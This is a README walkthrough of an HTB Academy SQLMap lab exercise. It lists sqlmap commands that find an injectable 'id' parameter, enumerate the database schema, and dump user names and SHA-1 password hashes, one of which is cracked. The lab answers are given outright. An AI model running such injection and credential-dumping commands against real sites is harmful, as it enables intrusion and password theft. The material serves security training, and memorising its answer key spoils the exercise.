
# HTB Academy -- SQLMap Essentials: Case #1

## Overview

This README documents the commands and findings from the supplied Kali
Linux terminal output for **SQLMap Essentials -- Case #1**.

**Target used in the lab**

``` text
http://154.57.164.66:39824/case1.php?id=1
```

**Tool:** SQLMap 1.10.12\
**Backend DBMS identified:** MySQL / MariaDB\
**Web server identified:** Apache 2.4.38 on Debian 10

> Use these commands only against the authorized HTB Academy lab
> instance. The target address and port may change when the lab is
> restarted.

------------------------------------------------------------------------

## Answers

  --------------------------------------------------------------------------------
  Question                Answer                  Evidence
  ----------------------- ----------------------- --------------------------------
  What's the name of the  `PARAMETER_STYLE`       SQLMap's `--search -C style`
  column containing                               result in
  `style` in its name?                            `information_schema.ROUTINES`.

  What's the Kimberly     `Enizoom1609`           The dumped `testdb.users` result
  user's password?                                maps Kimberly Wright's SHA-1
                                                  hash to this recovered password.
  --------------------------------------------------------------------------------

------------------------------------------------------------------------

## 1. Initial attempt and parameter discovery

The first command did not include a query parameter, so SQLMap had
nothing to test:

``` bash
sqlmap -u "154.57.164.66:39824" --schema
```

The terminal returned:

``` text
[CRITICAL] no parameter(s) found for testing in the provided data
```

The corrected command included the `id` GET parameter:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --schema
```

SQLMap identified `id` as injectable and detected the backend as MySQL
(MariaDB fork). The output reported several injection techniques,
including boolean-based blind, error-based, stacked queries, time-based
blind, and UNION query. It also determined that the query returned **6
columns**.

## 2. Enumerating the database schema

The `--schema` option was used to enumerate database names, tables, and
columns:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --schema
```

The relevant application database was:

``` text
testdb
```

The application tables shown in the output included:

-   `flag1`
-   `users`

The `users` table contained the following columns:

``` text
name
address
birthday
cc
email
id
occupation
password
phone
```

The `flag1` table contained:

``` text
content
id
```

## 3. Finding the column containing `style`

The following command searched column names for the text `style`:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --search -C style
```

SQLMap prompted whether `style` should be treated as a LIKE pattern or
an exact column name. The default LIKE option was used.

The relevant result was:

``` text
Database: information_schema
Table: ROUTINES

| Column          | Type       |
|-----------------|------------|
| PARAMETER_STYLE | varchar(8) |
```

Therefore, the answer is:

``` text
PARAMETER_STYLE
```

**Note:** SQLMap found this column in the system metadata database
`information_schema`, under the `ROUTINES` table. The terminal output
also showed a permission-denied warning when attempting to retrieve its
entries; the column name itself was successfully identified.

## 4. Retrieving the user password hashes

The next command selected the `name` and `password` columns from the
`users` table in `testdb`:

``` bash
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" \
-D testdb -T users -C name,password --dump
```

SQLMap recognized the values in the `password` column as possible SHA-1
hashes and offered a dictionary-based cracking option. The default
SQLMap wordlist was selected, and common password suffixes were enabled.

The relevant terminal output for Kimberly Wright was:

``` text
Kimberly Wright | d642ff0feca378666a8727947482f1a4702deba0 (Enizoom1609)
```

This maps the user's stored hash to the recovered password.

Therefore:

``` text
Kimberly Wright's password: Enizoom1609
```

## 5. Commands used -- quick reference

Run these in the authorized lab environment:

``` bash
# 1. Enumerate the schema
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --schema

# 2. Search for a column name containing "style"
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" --search -C style

# 3. Dump the name and password columns from the lab users table
sqlmap -u "http://154.57.164.66:39824/case1.php?id=1" \
-D testdb -T users -C name,password --dump
```

## 6. Key learning points

1.  A URL supplied to `-u` must include a testable parameter, such as
    `?id=1`.
2.  `--schema` enumerates database schemas, tables, and columns.
3.  `--search -C style` searches for column names matching the supplied
    text.
4.  `-D` selects a database, `-T` selects a table, and `-C` selects
    columns.
5.  `--dump` retrieves the selected table data.
6.  Password hashes are not plaintext passwords. A dictionary-based
    recovery result should be matched to the corresponding username in
    the dump.
7.  A permission warning can occur even when SQLMap is able to retrieve
    some metadata or rows through another supported technique.

## Conclusion

The supplied Case #1 terminal output supports both answers:

-   **Column containing `style`:** `PARAMETER_STYLE`
-   **Kimberly Wright's recovered password:** `Enizoom1609`

The findings above are based on the uploaded terminal output, not on an
independent re-test of the lab target.
